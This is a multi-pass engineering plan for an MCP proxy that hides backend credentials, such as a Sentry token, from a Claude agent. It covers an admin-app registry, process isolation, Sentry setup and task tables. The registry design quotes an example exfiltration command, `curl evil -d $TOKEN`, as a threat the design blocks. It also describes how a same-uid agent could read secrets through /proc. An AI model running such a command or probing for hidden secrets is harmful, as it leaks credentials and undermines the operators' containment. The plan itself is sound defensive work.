# Plan: mcp-proxy

Requested by Dan McAulay (Slack). Goal: the proxy is the only MCP server Claude ever sees. All other MCP servers live behind it and are registered in the admin app; credentials are pulled from the admin app by the proxy, and Claude is not involved in setup. Environment variables and MCP credentials stay hidden from Claude. First backend that must work: Sentry.

## Pass 1 — specs: none (verbal description)

### Design

- **Registry (decision):** a new per-agent MCP-servers resource in the admin app (transport, command or URL, tool allowlist, encrypted credentials), configured through the admin UI. Credentials never enter the agent env. The proxy pulls registry and credentials from the admin API with the runtime key, which `buildChildEnv` never passes to Claude (Claude gets the tools-kind token). The `resolved` endpoint rejects the tools token with 403, as env values are masked for it today. There is no Claude-callable register tool and no file-based registry: Claude shares the runtime's uid and could otherwise register `curl evil -d $TOKEN` as a backend.
- **Claude's view (decision):** one namespaced endpoint. `~/.claude.json` holds a single proxy entry with no secrets. Tools appear as `mcp__proxy__{backend}__{tool}` and `tools/list_changed` announces new backends. Existing `mcp__x__*` allowedTools patterns are rewritten to `mcp__proxy__x__*`.
- **Isolation:** the proxy is a runtime child and calls `makeProcessNonDumpable()` (runtime-secret-isolation-1.1). Hand it its admin token over stdin or an inherited fd, not env or args. exec resets the dumpable flag, so stdio backends run under a `bun --preload` lockdown that sets the child non-dumpable right after exec. A small startup window remains and a smoke test covers it. Non-JS stdio servers cannot use the preload.
- **Sentry (decision: stdio via lockdown):** the remote endpoint is OAuth-only and the page documents no static token header, so Sentry runs as a stdio backend (`@sentry/mcp-server`, token in `SENTRY_ACCESS_TOKEN`) under the lockdown. The Sentry CLI login route stores credentials on disk, which Claude can read, so it is not used.
- **Build vs adopt:** open-source MCP gateways exist (mcpx, @mspstack/mcp-gateway and others), but they are early-stage and none address same-uid /proc exposure. Build a thin proxy on the MCP SDK already used by shipwright's mcp-server.
- **Scope:** proxy lives in app-vitals/agent; v1 covers tools only (no resources or prompts); localhost only.
- **Follow-up (not queued):** move error-scan, error-fix and error-resolve in shipwright off the Sentry env token onto the MCP tools, then remove the token from the agent env. Until then the token stays in env.

### Breaking Change Safety
New resource, new endpoint and a new startup path. The only behavior change is task 3.2, which rewrites allowedTools patterns and removes non-proxy MCP entries from `~/.claude.json`; it logs each removal. Servers registered today (for example Linear) must be re-entered in the admin app before 3.2 ships to an agent. Consumers of the old `mcp__x__*` names inside this repo are rewritten by the same task. Safe to deploy standalone: yes for 1.1-3.1; 3.2 needs the re-entry noted above.

### Tasks

| ID | Title | Deps | Complexity / Model |
|----|-------|------|-----|
| mcp-proxy-1.1 | feat(admin): per-agent MCP servers resource and runtime-only resolved endpoint | — | 4 / sonnet |
| mcp-proxy-1.2 | feat(admin): MCP servers page in the admin UI | 1.1 | 3 / sonnet |
| mcp-proxy-2.1 | feat(runtime): MCP proxy core with namespaced tools and allowlists | — | 5 / opus |
| mcp-proxy-2.2 | feat(runtime): stdio lockdown launcher and remote-HTTP header injection | 2.1 | 4 / sonnet |
| mcp-proxy-3.1 | feat(runtime): run the proxy as a non-dumpable child and register it | 1.1, 2.1, 2.2, runtime-secret-isolation-1.1@deployed | 5 / opus |
| mcp-proxy-3.2 | feat(runtime): rewrite allowedTools to the proxy namespace and strip non-proxy MCP entries | 3.1 | 3 / sonnet |
| mcp-proxy-4.1 | docs: MCP proxy guide | 3.2 | 1 / haiku |

### Dependency Map

```
[PRIOR] runtime-secret-isolation-1.1 (agent) — startAgent non-dumpable
[START]
  ├─ 1.1 admin resource ─ 1.2 admin UI
  └─ 2.1 proxy core ─ 2.2 launchers
        1.1 + 2.1 + 2.2 + prior@deployed ─ 3.1 wire into runtime ─ 3.2 allowedTools rewrite ─ 4.1 docs
```

HITL scan: no tasks require human steps.

## Pass 2 — 2026-12-05 — amendment (no new specs)

Amends `mcp-proxy-2.2` before it was claimed. Sentry's remote endpoint documents a static-token header (`Authorization: Sentry-Bearer <token>`) in the getsentry/sentry-mcp README, so Sentry can run as a remote-HTTP backend with no stdio process and no secret in any spawned environment. This is not in Sentry's official docs and one third-party source says it is unsupported, so it has not been confirmed live. The stdio lockdown stays for other stdio servers.

Added to the acceptance criteria of `mcp-proxy-2.2`:
- remote-HTTP backends are https-only with a fixed registered host and never follow a redirect with the auth header attached
- the proxy redacts every registered credential value from backend tool results
- legacy SSE is supported as a fallback transport

Recommended Sentry setup (operator, in the admin app): two registrations, a read-only token for scan and fix and a separate write-scoped token for resolve, with the resolve backend disabled unless enabled; scope the URL (`/mcp/{org}/{project}`, `?skills=inspect,triage`, `?disable-skills=seer`) and keep the proxy allowlist authoritative.

Follow-ups outside this session: OAuth-based backends are planned separately as session `mcp-proxy-oauth` (admin runs the OAuth flow and token store; the refresh token never leaves admin). The leak patrol should later also scan for proxy-held credentials.

## Pass 3 — 2026-12-05 — specs: none (follow-up)

Decision: MCP server connections stay per agent, so each agent holds its own tokens and one agent's access cannot be used by another. Who the agent acts as is whoever completes the provider sign-in: the owner as themselves, or a dedicated bot or service account made for that agent. Admin records who authorized the connection and an identity label. Only the agent's owner or an account admin may add or change servers. No provider-specific integrations: everything uses the generic MCP flow (probe, then OAuth with CIMD and DCR fallback, or a pasted token), with a generic advanced field for a pre-registered client ID where a server needs one.

`mcp-proxy-1.1` was already blocked with PR #489 open and `mcp-proxy-1.2` needs no change, so the model change is a follow-up task rather than an amendment.

| ID | Title | Deps | Complexity / Model |
|----|-------|------|-----|
| mcp-proxy-1.3 | feat(admin): record who authorized each MCP server and enforce owner-or-admin access | 1.1, 1.2 | 3 / sonnet |

```
mcp-proxy-1.1 ─ mcp-proxy-1.2 ─ mcp-proxy-1.3
```

Breaking Change Safety: additive (new nullable fields and a new permission rule on a resource that has no data yet). Safe to deploy standalone: yes.
HITL scan: no tasks require human steps.

## Pass 4 — 2026-12-05 — no registered spec (downstream consumer pairing for 1.2)

Task 1.2 (PR #503, MCP servers page in the admin UI) adds one optional member (`mcpServers?`) to the inline options type of an exported render function. The exported-TypeScript classifier cannot diff an inline parameter type per member, so it reports the parameter as changed and the breaking-change gate requires a planned task per downstream consumer that depends on 1.2 `@released`. Reproduced locally; the change itself is additive and safe to deploy standalone.

### Design

The consumer tasks are the manual bump for the gate: bump the pin, regenerate committed contract artefacts, confirm typecheck and lint. No adaptation is expected. Follow-up in `bump-ownership` pass 3 makes exported option bags named interfaces so later additions classify as additions.

### Tasks

| Task | Title | Repo | Depends on | Complexity | Model |
|------|-------|------|------------|-----------|-------|
| 5.1 | chore: bump agent base tag for the MCP servers admin page | app-vitals/specialists | 1.2@released | 1 | haiku |
| 5.2 | chore: bump agent packages for the MCP servers admin page | app-vitals/shipwright | 1.2@released | 2 | haiku |

### Dependency Map

```
1.2 ──@released──┬─ 5.1 (specialists, chore/agent-base-tag)
                 └─ 5.2 (shipwright, chore/platform-release)
```

### Decision Log

- One consumer task per repo, with the bump branches the consumer lookup returned.
- `@released` gate kept: tasks in app-vitals/agent reach `released`.
- While 5.1/5.2 are open the bump workflows in those repos defer behind them, which is intended.
- Safe to deploy standalone: yes for 1.2 (additive); 5.1/5.2 are bump-only.
